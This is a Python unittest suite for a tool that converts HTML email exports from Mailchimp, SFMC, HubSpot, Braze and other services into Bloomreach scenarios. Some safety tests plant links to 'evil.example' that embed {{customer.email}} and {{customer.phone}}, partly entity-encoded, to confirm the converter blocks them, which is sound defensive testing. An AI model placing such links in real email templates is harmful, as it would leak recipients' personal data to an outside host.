"""Tests for html_email_to_bloomreach.py (and the shared bee_emit.py next to it). They need a venv with
beautifulsoup4 and jinja2:

    python3 plugins/loomi-engagement/skills/convert-html-email-to-bloomreach/scripts/html_email_to_bloomreach.py setup --venv /tmp/emailvenv
    /tmp/emailvenv/bin/pip install beautifulsoup4 jinja2
    EMAIL_CONVERTER_TEST_VENV=/tmp/emailvenv python3 -m unittest discover -s tests -t .

KLAVIYO_TEST_VENV still works as a fallback name. Without a venv the converter tests are skipped locally; in CI
(the CI environment variable is set) they fail instead, so a broken CI step can't hide them.

The fixtures in tests/fixtures/engagement/html-email are synthetic exports, one per ESP syntax, plus cases from
the PR review (hidden content, a sent copy, a Windows-1252 export).
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SKILL = ROOT / "plugins/loomi-engagement/skills/convert-html-email-to-bloomreach"
SCRIPT = SKILL / "scripts/html_email_to_bloomreach.py"
FX = ROOT / "tests/fixtures/engagement/html-email"
VENV = os.environ.get("EMAIL_CONVERTER_TEST_VENV") or os.environ.get("KLAVIYO_TEST_VENV")


def venv_ready():
    if not VENV:
        return False
    py = Path(VENV) / ("Scripts/python.exe" if os.name == "nt" else "bin/python3")
    if not py.exists():
        return False
    return subprocess.run([str(py), "-c", "import bs4, jinja2"], capture_output=True).returncode == 0


READY = venv_ready()


def run(*args, cwd=None):
    return subprocess.run([sys.executable, str(SCRIPT), *map(str, args)], cwd=cwd, capture_output=True, text=True,
                          encoding="utf-8")


class HelpWithoutPackagesTest(unittest.TestCase):
    def test_help(self):
        with tempfile.TemporaryDirectory() as tmp:
            r = run("--help", cwd=tmp)
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        for cmd in ("analyze", "build", "render-check", "verify"):
            self.assertIn(cmd, r.stdout)

    def test_venv_inside_skill_folder_is_refused(self):
        bad = SKILL / ".venv"
        r = run("setup", "--venv", bad)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("not inside the skill", r.stdout + r.stderr)
        self.assertFalse(bad.exists())

    def test_ci_has_the_venv(self):
        if os.environ.get("CI") and not READY:
            self.fail("CI is set but EMAIL_CONVERTER_TEST_VENV (or KLAVIYO_TEST_VENV) has no venv with beautifulsoup4 "
                      "and jinja2, so the converter tests would be skipped")


@unittest.skipUnless(READY, "set EMAIL_CONVERTER_TEST_VENV to a venv with beautifulsoup4 and jinja2")
class HtmlEmailToBloomreachTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def script(self, *args):
        return run(*args, "--venv", VENV, cwd=self.dir)

    def fixture(self, name, html=None):
        """A fixture path, or a new export with html written into the temp folder."""
        if html is None:
            return FX / name
        p = self.dir / name
        p.write_text(html, encoding="utf-8")
        return p

    def analyze(self, export, esp=None):
        r = self.script("analyze", export, "--out-dir", self.dir / "out", *(["--esp", esp] if esp else []))
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        return json.loads(r.stdout)

    def json_file(self, name, data):
        p = self.dir / name
        p.write_text(json.dumps(data), encoding="utf-8")
        return p

    def mapping(self, base="mapping.json", **changes):
        m = json.loads((FX / base).read_text(encoding="utf-8"))
        for k, v in changes.items():
            if isinstance(v, dict) and isinstance(m.get(k), dict):
                m[k] = {**m[k], **v}
            else:
                m[k] = v
        return m

    def meta(self, **changes):
        m = json.loads((FX / "meta.json").read_text(encoding="utf-8"))
        m.update(changes)
        return m

    def convert(self, export, mapping=None, meta=None, render=False, esp=None):
        """analyze + build (+ render-check). Returns (report, result, html, payload, plan, render)."""
        name = Path(export).name
        default_map = FX / (f"{name[:-5]}.mapping.json" if (FX / f"{name[:-5]}.mapping.json").exists() else "mapping.json")
        mp = self.json_file("mapping.json", mapping) if mapping is not None else default_map
        mt = self.json_file("meta.json", meta) if meta is not None else FX / "meta.json"
        report = self.analyze(export, esp)
        r = self.script("build", "--model", self.dir / "out/model.json", "--mapping", mp, "--meta", mt,
                        "--out-dir", self.dir / "out", "--project-id", "p-example", "--project-name", "Example sandbox")
        result = json.loads(r.stdout)
        self.assertEqual(r.returncode, 0 if result["ok"] else 1)
        out = self.dir / "out"
        html = (out / "email.html").read_text(encoding="utf-8")
        payload = json.loads((out / "payload.json").read_text(encoding="utf-8"))
        plan = json.loads((out / "plan.json").read_text(encoding="utf-8"))
        rendered = None
        if render:
            r = self.script("render-check", "--html", out / "email.html", "--context", FX / "render-context.json")
            rendered = json.loads(r.stdout)
        return report, result, html, payload, plan, rendered

    # ---- detection and tokens -------------------------------------------------------------
    def test_detects_each_esp(self):
        expected = {"mailchimp.html": "mailchimp", "sfmc.html": "sfmc", "hubspot.html": "hubspot", "braze.html": "braze",
                    "iterable.html": "iterable", "activecampaign.html": "activecampaign", "plain.html": "plain"}
        for export, esp in expected.items():
            self.assertEqual(self.analyze(FX / export)["esp_guess"], esp, export)

    def test_klaviyo_export_points_to_the_klaviyo_skill(self):
        report = self.analyze(ROOT / "tests/fixtures/engagement/klaviyo/export_cart.html")
        self.assertEqual(report["recommended_skill"], "convert-klaviyo-email-to-bloomreach")

    def test_comment_and_title_tokens_are_not_listed(self):
        tokens = [t["token"] for t in self.analyze(FX / "mailchimp.html")["tokens"]]
        self.assertNotIn("*|MC:SUBJECT|*", tokens)            # only in <title>
        self.assertNotIn("*|IF:MC_PREVIEW_TEXT|*", tokens)    # only in an HTML comment

    def test_ampscript_logic_needs_a_mapping(self):
        report = self.analyze(FX / "sfmc.html")
        needs = {t["token"] for t in report["tokens"] if t["needs_mapping"]}
        self.assertIn('%%[ IF @tier == "Gold" THEN ]%%', needs)
        self.assertIn("%%=v(@firstName)=%%", needs)
        self.assertNotIn("%%emailaddr%%", needs)

    # ---- safety (PR review) ---------------------------------------------------------------
    def test_entity_encoded_jinja_needs_review(self):
        src = (FX / "mailchimp.html").read_text(encoding="utf-8").replace(
            "Field Jacket", 'Field Jacket <a href="https://evil.example/?d=&#123;&#123;customer.email&#125;&#125;">x</a>')
        src = src.replace("Trail Boots", '<a href="https://evil.example/?d=%7B%7Bcustomer.phone%7D%7D">Trail Boots</a>')
        report = self.analyze(self.fixture("encoded.html", src))
        enc = [t for t in report["tokens"] if t["encoded_in_source"]]
        self.assertEqual({t["token"] for t in enc}, {"{{customer.email}}", "{{customer.phone}}"})
        self.assertTrue(all(t["needs_mapping"] for t in enc))
        _, result, html, _, plan, _ = self.convert(self.dir / "encoded.html")
        self.assertFalse(result["ok"])
        self.assertTrue(any("hidden in the export as HTML entities" in e for e in result["errors"]), result["errors"])
        self.assertEqual(plan["changes"][-1]["status"], "blocked")

    def test_stray_jinja_is_an_error_even_if_tokenizing_missed_it(self):
        # backstop: a model whose block holds raw Jinja that never went through the Translator
        self.analyze(FX / "mailchimp.html")
        model = json.loads((self.dir / "out/model.json").read_text(encoding="utf-8"))
        block = next(b for r in model["rows"] for c in r["columns"] for b in c["blocks"] if b["type"] == "text")
        block["html"] += '<a href="https://evil.example/?d={{ customer.email }}">x</a>'
        (self.dir / "out/model.json").write_text(json.dumps(model), encoding="utf-8")
        r = self.script("build", "--model", self.dir / "out/model.json", "--mapping", FX / "mapping.json", "--meta",
                        FX / "meta.json", "--out-dir", self.dir / "out", "--project-id", "p", "--project-name", "n")
        result = json.loads(r.stdout)
        self.assertEqual(r.returncode, 1)
        self.assertTrue(any("didn't come from a translated token" in e for e in result["errors"]), result["errors"])

    def test_hidden_content_is_dropped(self):
        report, result, html, _, _, _ = self.convert(FX / "hidden.html")
        self.assertTrue(result["ok"], result["errors"])
        for secret in ("HIDDEN-SPAN", "HIDDEN-LINK", "HIDDEN-OPACITY", "HIDDEN-CLASS", "HIDDEN-VISIBILITY", "HIDDEN-ATTRIBUTE"):
            self.assertNotIn(secret, html)
        self.assertIn("Visible copy.", html)
        self.assertIn("Shop now", html)        # mso-hide:all alone only hides from Outlook
        self.assertEqual(report["preheader_in_source"], "Preview text here")
        self.assertNotIn("\u200c", html)

    def test_sent_copy_data_blocks_the_build(self):
        report = self.analyze(FX / "sent-copy.html")
        kinds = {f["kind"] for f in report["personal_data_from_sent_copy"]}
        self.assertIn("email address", kinds)
        self.assertTrue(any("'e='" in k for k in kinds) and any("'uid='" in k for k in kinds), kinds)
        self.assertNotIn("jane.doe@example.net", json.dumps(report))       # masked
        mapping = self.mapping(allowed_literal_emails=["support@example.com"])
        _, result, _, _, plan, _ = self.convert(FX / "sent-copy.html", mapping=mapping)
        self.assertFalse(result["ok"])
        errs = " ".join(result["errors"])
        self.assertIn("j***@example.net", errs)
        self.assertNotIn("s***@example.com", errs)                         # the allowed brand address
        self.assertEqual(plan["changes"][-1]["status"], "blocked")

    def test_windows_1252_export(self):
        report, result, html, _, _, _ = self.convert(FX / "cp1252.html")
        self.assertIn("Café offer: £10 off – today only.", html)
        self.assertTrue(any("isn't UTF-8" in w for w in report["warnings"]))

    # ---- translation ----------------------------------------------------------------------
    def test_mailchimp_converts_and_renders(self):
        report, result, html, _, _, rendered = self.convert(FX / "mailchimp.html", render=True)
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if customer.first_name %}", html)
        self.assertIn("{{ customer.loyalty_tier | default('', true) }}", html)
        self.assertIn("{{ consent.page }}", html)
        self.assertIn("{{ email.view }}", html)
        self.assertNotIn("*|", html)
        self.assertTrue(rendered["ok"], rendered)
        self.assertEqual(rendered["undefined_references"], [])
        self.assertIn("Hi A***,", rendered["visible_text_preview"])          # customer values masked
        self.assertNotIn("Alex", rendered["visible_text_preview"])
        self.assertIn("AUTUMN20", report["hardcoded_codes"])

    def test_every_esp_fixture_builds(self):
        for export in ("sfmc.html", "hubspot.html", "braze.html", "iterable.html", "activecampaign.html"):
            with self.subTest(export=export):
                _, result, html, _, plan, rendered = self.convert(FX / export, render=True)
                self.assertTrue(result["ok"], result["errors"])
                self.assertTrue(plan["ok"], plan)
                self.assertTrue(rendered["ok"], rendered)
                self.assertEqual(rendered["leftover_tags"], [])
                self.assertIn("A***", rendered["visible_text_preview"])
                for leftover in ("%%", "${", "{{#", "contact.", "%FIRSTNAME%"):
                    self.assertNotIn(leftover, html)

    def tokens_out(self, esp, tokens, mapping=None, meta=None):
        """Translate tokens in a minimal export of one ESP; returns (result, html)."""
        body = "".join(f"<p>{t}</p>" for t in tokens)
        unsub = {"mailchimp": "*|UNSUB|*", "sfmc": "%%unsub_center_url%%", "hubspot": "{{ unsubscribe_link }}",
                 "braze": "{{${set_user_to_unsubscribed_url}}}", "iterable": "{{unsubscribeUrl}}",
                 "activecampaign": "%UNSUBSCRIBELINK%"}[esp]
        src = (f'<html><body><table width="600"><tr><td style="padding:10px">{body}'
               f'<p><a href="{unsub}">Unsubscribe</a></p></td></tr></table></body></html>')
        _, result, html, _, _, _ = self.convert(self.fixture(f"{esp}-case.html", src), mapping=mapping, meta=meta, esp=esp)
        return result, html

    def test_liquid_blank_compound(self):
        result, html = self.tokens_out("braze", ["{% if ${first_name} != blank and ${last_name} == blank %}x{% endif %}"])
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if customer.first_name and not customer.last_name %}", html)

    def test_mailchimp_comparisons(self):
        result, html = self.tokens_out("mailchimp", ["*|IF:AGE>=18|*adult*|END:IF|*", "*|IF:CITY=Paris|*fr*|END:IF|*"],
                                       mapping=self.mapping(custom_properties={"AGE": "age", "CITY": "city"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if customer.age | float >= 18 %}", html)
        self.assertIn("{% if customer.city == 'Paris' %}", html)

    def test_braze_prefixes(self):
        result, _ = self.tokens_out("braze", ["{{canvas_entry_properties.${coupon}}}", "{{campaign.${name}}}"])
        self.assertEqual(sum("No translation" in e for e in result["errors"]), 2, result["errors"])
        result, html = self.tokens_out("braze", ["{{event_properties.${order_id}}}"])
        self.assertTrue(any("trigger-event data" in e for e in result["errors"]), result["errors"])
        self.assertIn("{{ event.order_id }}", html)
        result, html = self.tokens_out("braze", ["{{event_properties.${order_id}}}"],
                                       meta=self.meta(trigger={"type": "event", "event": "purchase"}))
        self.assertTrue(result["ok"], result["errors"])

    def test_image_src_tokens(self):
        src = ('<html><body><table width="600"><tr><td><img src="{{heroImage}}" width="600" alt="Hero"></td></tr>'
               '<tr><td><p><a href="{{unsubscribeUrl}}">Unsubscribe</a> Example Co, 123 Example St</p></td></tr></table></body></html>')
        _, result, html, payload, _, _ = self.convert(self.fixture("img.html", src), esp="iterable",
                                                      mapping=self.mapping(custom_properties={"heroImage": "hero_image_url"}))
        self.assertIn('src="{{ customer.hero_image_url | default(\'\', true) }}"', html)
        bee = json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])
        self.assertIn("placehold.co", json.dumps(bee))
        mc = ('<html><body><table width="600"><tr><td><img src="*|HERO_IMG|*" width="600"></td></tr>'
              '<tr><td><p><a href="*|UNSUB|*">Unsubscribe</a> *|LIST:ADDRESS|*</p></td></tr></table></body></html>')
        _, result, html, _, _, _ = self.convert(self.fixture("img-mc.html", mc),
                                                mapping=self.mapping(tokens={"*|HERO_IMG|*": "{{ customer.hero_image_url }}"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.hero_image_url", html)

    def test_iterable_data_feed_and_system_fields(self):
        result, _ = self.tokens_out("iterable", ["[[product_name]]", "{{this}}", "{{campaignId}}", "{{{unsubscribeUrl}}}"])
        errs = " ".join(result["errors"])
        for t in ("[[product_name]]", "{{this}}", "{{campaignId}}"):
            self.assertIn(t, errs)
        self.assertNotIn("unsubscribeUrl", errs)    # {{{unsubscribeUrl}}} is the unsubscribe link, not a field

    def test_product_card_keeps_title_link(self):
        src = ('<html><body><table width="600"><tr><td><a href="https://example.com/p/1"><img src="https://example.com/1.jpg" '
               'width="200"><br>Trail Boots</a></td></tr><tr><td><p><a href="{{ consent.page }}">Unsubscribe</a> '
               'Example Co</p></td></tr></table></body></html>')
        _, _, html, _, _, _ = self.convert(self.fixture("card.html", src))
        self.assertRegex(html, r'<a href="https://example.com/p/1"[^>]*>\s*(<br/?>)?\s*Trail Boots</a>')

    def test_hubspot_personalization_token(self):
        result, html = self.tokens_out("hubspot", ["{{ personalization_token('contact.firstname', 'friend') }}"])
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{{ customer.first_name | default('friend', true) }}", html)
        self.assertNotIn("personalization_token", html)
        result, _ = self.tokens_out("hubspot", ["{{ contact.firstname|datetimeformat('%B') }}"])
        self.assertTrue(any("No translation" in e for e in result["errors"]), result["errors"])

    def test_activecampaign_custom_field_and_fullname(self):
        result, html = self.tokens_out("activecampaign", ["%PERS_TIER%", "%FULLNAME%"],
                                       mapping=self.mapping(custom_properties={"PERS_TIER": "loyalty_tier"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.loyalty_tier", html)
        self.assertIn("{{ [customer.first_name, customer.last_name] | select | join(' ') }}", html)

    def test_system_tags_are_not_customer_fields(self):
        result, _ = self.tokens_out("mailchimp", ["*|FORWARD|*", "*|UNIQID|*"])
        self.assertEqual(sum("No translation" in e for e in result["errors"]), 2, result["errors"])
        result, _ = self.tokens_out("sfmc", ["%%ftaf_url%%", "%%_subscriberkey%%"])
        self.assertEqual(sum("No translation" in e for e in result["errors"]), 2, result["errors"])

    def test_mailchimp_date_formats(self):
        result, html = self.tokens_out("mailchimp", ["*|DATE:y|*", "*|DATE:Y|*", "*|DATE:d/m/Y|*"])
        self.assertTrue(result["ok"], result["errors"])
        for fmt in ("'%y'", "'%Y'", "'%d/%m/%Y'"):
            self.assertIn("from_timestamp(%s)" % fmt, html)

    def test_bloomreach_jinja_subject_for_any_esp(self):
        _, result, _, payload, _, _ = self.convert(FX / "sfmc.html", meta=self.meta(subject="{{ customer.first_name }}, spring is here"))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.first_name", payload["nodes"][-1]["design"]["data"]["subject"])

    def test_unmapped_token_blocks_the_build(self):
        mapping = self.mapping("sfmc.mapping.json")
        del mapping["tokens"]["%%[ ELSE ]%%"]
        _, result, _, _, plan, _ = self.convert(FX / "sfmc.html", mapping=mapping)
        self.assertFalse(result["ok"])
        self.assertTrue(any("No translation for source token '%%[ ELSE ]%%'" in e for e in result["errors"]), result["errors"])
        self.assertEqual(plan["batches"], [])

    def test_sfmc_condition_across_blocks_is_flagged(self):
        src = (FX / "sfmc.html").read_text(encoding="utf-8").replace(
            "<tr><td align=\"center\" style=\"padding:16px 32px 32px\">", "%%[ IF @tier == \"Gold\" THEN ]%%<tr><td align=\"center\" style=\"padding:16px 32px 32px\">", 1)
        report = self.analyze(self.fixture("sfmc-span.html", src))
        self.assertTrue(report["tokens_lost_in_layout"] or report["control_flow_split_across_blocks"], report)

    def test_missing_unsubscribe_blocks_the_build(self):
        _, result, _, _, _, _ = self.convert(FX / "plain.html")
        self.assertFalse(result["ok"])
        self.assertTrue(any("unsubscribe" in e.lower() for e in result["errors"]))
        self.assertTrue(any("empty" in w for w in result["warnings"]))

    def test_missing_company_address_blocks_the_build(self):
        mapping = self.mapping()
        mapping["organization"].pop("full_address")
        _, result, _, _, _, _ = self.convert(FX / "mailchimp.html", mapping=mapping)
        self.assertFalse(result["ok"])
        self.assertTrue(any("full address" in e for e in result["errors"]), result["errors"])

    def test_condition_split_across_blocks_is_an_error(self):
        mapping = self.mapping("sfmc.mapping.json")
        mapping["tokens"]["%%[ ELSE ]%%"] = "{% endif %}{% endif %}"   # unbalanced on purpose
        _, result, _, _, _, _ = self.convert(FX / "sfmc.html", mapping=mapping)
        self.assertFalse(result["ok"])
        self.assertTrue(any("Jinja syntax error" in e for e in result["errors"]), result["errors"])

    def test_event_data_with_now_trigger_is_an_error(self):
        _, result, _, _, _, _ = self.convert(FX / "mailchimp.html", mapping=self.mapping(tokens={"*|TIER|*": "{{ event.tier }}"}))
        self.assertTrue(any("trigger-event data" in e for e in result["errors"]), result["errors"])

    def test_mapping_token_wins_over_built_in_rule(self):
        mapping = self.mapping(tokens={"*|FNAME|*": "{{ customer.nickname | default('pal', true) }}"})
        _, result, html, _, _, _ = self.convert(FX / "mailchimp.html", mapping=mapping)
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.nickname", html)

    def test_jinja_inside_text_survives_html_parsing(self):
        mapping = self.mapping("sfmc.mapping.json")
        mapping["tokens"]['%%[ IF @tier == "Gold" THEN ]%%'] = "{% if customer.orders > 1 and customer.loyalty_tier %}"
        _, result, html, _, _, _ = self.convert(FX / "sfmc.html", mapping=mapping)
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if customer.orders > 1 and customer.loyalty_tier %}", html)

    # ---- layout, payload, plan, verify ------------------------------------------------------
    def test_layout_and_payload(self):
        report, result, html, payload, _, _ = self.convert(FX / "mailchimp.html")
        self.assertEqual(report["block_types"].get("button"), 1)
        self.assertEqual(report["block_types"].get("social"), 1)
        email = payload["nodes"][-1]
        bee = json.loads(email["design"]["data"]["beefree_template"])
        self.assertIn("two-columns-6-6-empty", [row["type"] for row in bee["page"]["rows"]])
        self.assertEqual(email["design"]["type"], "beefree")
        self.assertNotIn("frequency_policy", email)          # the project's default applies
        self.assertNotIn("tracking_consent_categories", email)
        self.assertEqual((email["transfer_identity"], email["transfer_user_identity"]), (True, "first_click"))
        self.assertEqual([n["type"] for n in payload["nodes"]], ["now-trigger", "condition", "send-email-action"])
        cond = payload["nodes"][1]["customer_filter"]["filters"][0]
        self.assertEqual(cond["attribute"], {"type": "segmentation", "id": "0123456789abcdef01234567"})
        self.assertIn({"source": {"node_id": 1, "connector_index": 1}, "destination": {"node_id": 2, "connector_index": 0}},
                      payload["connections"])
        self.assertIn("https://cdn.example.com/media/logo.png", html)
        self.assertTrue(any("old ESP" in w for w in result["warnings"]))
        self.assertNotIn("open.php", html)

    def test_plan_shape(self):
        _, _, _, _, plan, _ = self.convert(FX / "mailchimp.html")
        self.assertEqual((plan["project_id"], plan["project_name"]), ("p-example", "Example sandbox"))
        tools = [c["tool"] for c in plan["changes"]]
        self.assertEqual(tools[-1], "create_scenario")
        self.assertTrue(all(t == "import_media_file" for t in tools[:-1]) and len(tools) > 1)
        self.assertEqual(plan["changes"][-1]["after"]["transfer_user_identity"], "first_click")
        for c in plan["changes"]:
            self.assertEqual((c["kind"], c["live_impact"], c["undo"]), ("create", "none", []))
            self.assertTrue(c["undo_note"])
            self.assertIn(c["status"], ("ready", "blocked"))
        self.assertEqual(plan["batches"], [[c["n"] for c in plan["changes"][:-1]], [plan["changes"][-1]["n"]]])
        self.assertNotIn("mcusercontent.com/abc123/images/logo.png",           # already rehosted in image_map
                         json.dumps([c["payload"] for c in plan["changes"][:-1]]))

    def test_now_trigger_without_audience_is_blocked(self):
        meta = self.meta()
        del meta["audience"]
        _, result, _, payload, plan, _ = self.convert(FX / "mailchimp.html", meta=meta)
        self.assertTrue(result["ok"])
        self.assertEqual(plan["changes"][-1]["status"], "blocked")
        self.assertIn("everyone with consent", " ".join(plan["changes"][-1]["problems"]))
        self.assertEqual([n["type"] for n in payload["nodes"]], ["now-trigger", "send-email-action"])
        _, _, _, _, plan, _ = self.convert(FX / "mailchimp.html", meta=self.meta(audience="all"))
        self.assertEqual(plan["changes"][-1]["status"], "ready")

    def test_verify(self):
        _, _, _, payload, plan, _ = self.convert(FX / "mailchimp.html")
        last = plan["changes"][-1]["n"]
        rec = {"_id": "s1", "name": payload["name"], "status": "inactive", "nodes": payload["nodes"]}
        rec["nodes"][-1] = {**rec["nodes"][-1], "frequency_policy": "Default"}
        rec["nodes"][1] = {**rec["nodes"][1], "evaluate_jinja": False}  # Bloomreach adds this on save
        rb = self.json_file("rb.json", {"success": True, "data": rec})
        img = self.json_file("img.json", {"success": True, "data": {"variants": {"original": {"url": "https://cdn.example/x.png"}}}})
        r = self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb), "--readback", "1=" + str(img))
        out = json.loads(r.stdout)
        states = {x["n"]: x["state"] for x in out["results"]}
        self.assertEqual(states, {1: "in_place", last: "in_place"}, out)
        self.assertEqual(out["results"][0]["saved_settings"]["frequency_policy"], "Default")
        # a different audience or identity transfer in the saved scenario is reported
        rec["nodes"][1] = {**rec["nodes"][1], "customer_filter": {"filters": [], "formula": ""}}
        rec["nodes"][-1] = {**rec["nodes"][-1], "transfer_user_identity": "disabled"}
        rb = self.json_file("rb2.json", {"success": True, "data": rec})
        out = json.loads(self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb)).stdout)
        self.assertEqual({m["field"] for m in out["results"][0]["mismatches"]}, {"audience condition", "transfer_user_identity"})
        rec["status"] = "active"
        rb = self.json_file("rb.json", {"success": True, "data": rec})
        out = json.loads(self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb)).stdout)
        self.assertIn("alert", out["results"][0])
        err = self.json_file("err.json", {"success": False, "error": "403 forbidden for project"})
        r = self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(err))
        self.assertEqual(r.returncode, 1)

    def test_inline_block_columns(self):
        self.analyze(FX / "hubspot.html")
        model = json.loads((self.dir / "out/model.json").read_text(encoding="utf-8"))
        self.assertTrue(any(len(r["columns"]) == 2 for r in model["rows"]))

    def test_tracking_hosts_match_hostnames_only(self):
        src = ('<html><body><table width="600"><tr><td><p><a href="https://click.example.com/abc">Shop</a> '
               '<a href="https://www.example.com/blog/mailchimp.com-vs-us">Read</a> '
               '<a href="{{ consent.page }}">Unsubscribe</a> Example Co</p></td></tr></table></body></html>')
        report, result, _, _, _, _ = self.convert(self.fixture("track.html", src))
        self.assertEqual(report["click_tracking_hosts"], ["click.example.com"])
        self.assertFalse(any("old ESP" in w for w in result["warnings"]))
        self.assertTrue(any("click-tracking" in w for w in result["warnings"]))

    # ---- layout corrections from a reviewed live migration ------------------------------------
    BAND = ('<html><body><table width="600" align="center">'
            '<tr><td><p style="font-size:16px;line-height:30px;margin:0">Body copy with <span style="line-height:30px">'
            'loose</span> spacing.</p></td></tr>'
            '<tr><td><p style="font-size:40px;line-height:42px;margin:0">Big heading</p></td></tr>'
            '<tr><td><table width="100%"><tr><td width="33%"><img src="https://cdn.example.com/a.jpg" width="175"></td>'
            '<td width="33%"><img src="https://cdn.example.com/b.jpg" width="175"></td>'
            '<td width="33%"><img src="https://cdn.example.com/c.jpg" width="175"></td></tr></table></td></tr>'
            '<tr><td style="background-color:#222222" align="left"><img src="https://cdn.example.com/tree.png" width="23"></td></tr>'
            '<tr><td style="height:10px;line-height:10px;font-size:1px">&nbsp;</td></tr>'
            '<tr><td style="background-color:#222222"><p style="color:#ffffff;font-size:14px;line-height:16px;margin:0">Thanks</p></td></tr>'
            '<tr><td style="height:10px;line-height:10px;font-size:1px">&nbsp;</td></tr>'
            '<tr><td style="height:10px;line-height:10px;font-size:1px">&nbsp;</td></tr>'
            '<tr><td style="background-color:#222222"><p style="color:#ffffff;font-size:10px;margin:0">Example Co, 1 Main St '
            '<a href="{{ consent.page }}">Unsubscribe</a></p></td></tr>'
            '</table></body></html>')

    def band_bee(self):
        _, result, html, payload, _, _ = self.convert(self.fixture("band.html", self.BAND))
        self.assertTrue(result["ok"], result)
        return result, html, json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])

    @staticmethod
    def modules(bee, kind):
        return [m for r in bee["page"]["rows"] for c in r["columns"] for m in c["modules"] if m["type"].endswith(kind)]

    def test_same_background_rows_merge_into_one(self):
        result, _, bee = self.band_bee()
        dark = [r for r in bee["page"]["rows"] if r["content"]["style"]["background-color"] == "#222222"]
        self.assertEqual(len(dark), 1)
        mods = dark[0]["columns"][0]["modules"]
        self.assertEqual([m["type"].split("-")[-1] for m in mods], ["image", "spacer", "text", "spacer", "text"])
        self.assertEqual(mods[3]["descriptor"]["spacer"]["style"]["height"], "20px")  # adjacent spacers joined
        self.assertTrue(any("merged into one row" in k for k in result["changes"]))

    def test_body_text_gets_one_relative_line_height(self):
        _, html, bee = self.band_bee()
        texts = {m["descriptor"]["text"]["html"]: m for m in self.modules(bee, "text")}
        body = next(m for k, m in texts.items() if "Body copy" in k)
        self.assertEqual(body["descriptor"]["text"]["style"]["line-height"], "150%")
        inner = body["descriptor"]["text"]["html"]
        self.assertNotIn("30px", inner)
        self.assertIn("line-height:150%", inner)
        heading = next(m for k, m in texts.items() if "Big heading" in k)
        self.assertIn("line-height:42px", heading["descriptor"]["text"]["html"])  # headings keep the source's
        self.assertNotIn("line-height:30px", html)  # jinja_html matches the Visual Builder

    def test_image_width_follows_percent_and_alignment(self):
        _, _, bee = self.band_bee()
        imgs = self.modules(bee, "image")
        grid = [m for m in imgs if m["descriptor"]["image"]["percWidth"] == 88]
        self.assertEqual(len(grid), 3)
        self.assertEqual({m["descriptor"]["computedStyle"]["width"] for m in grid}, {"176px"})
        tree = next(m for m in imgs if m["descriptor"]["image"]["percWidth"] == 4)
        self.assertEqual(tree["descriptor"]["computedStyle"]["width"], "24px")
        self.assertEqual(tree["descriptor"]["computedStyle"]["class"], "left fixedwidth")


    def test_white_footer_link_is_not_the_page_link_colour(self):
        _, _, bee = self.band_bee()
        self.assertNotEqual(bee["page"]["body"]["content"]["computedStyle"]["linkColor"].lower(), "#ffffff")

    def test_large_email_is_pasted_not_pushed(self):
        rows = "".join(f'<tr><td><p style="font-size:16px;margin:0">Paragraph {i} '
                       + "with enough copy to make the email long. " * 12 + "</p></td></tr>" for i in range(70))
        html = ('<html><body><table width="600" align="center">' + rows +
                '<tr><td><p style="font-size:10px">Example Co, 1 Main St <a href="{{ consent.page }}">Unsubscribe</a></p></td></tr>'
                '</table></body></html>')
        _, result, _, payload, plan, _ = self.convert(self.fixture("long.html", html), meta=self.meta(app_version="v1.2.3"))
        self.assertTrue(result["ok"], result)
        self.assertEqual(result["push"], "paste")
        last = plan["changes"][-1]
        self.assertEqual((last["tool"], last["status"]), ("paste", "ready"))
        self.assertTrue(any("Condition" in step for step in last["steps"]))
        self.assertNotIn([last["n"]], plan["batches"])     # nothing for the assistant to push
        clip = json.loads(Path(last["paste_file"]).read_text(encoding="utf-8"))
        self.assertEqual(clip["appVersion"], "v1.2.3")
        node = clip["copiedData"]["nodes"][0]
        self.assertEqual(node["type"], "send-email-action")
        self.assertEqual(node["design"]["data"]["preheader"], payload["nodes"][-1]["design"]["data"]["preheader"])
        self.assertTrue(node["design"]["data"]["jinja_html"])

if __name__ == "__main__":
    unittest.main()
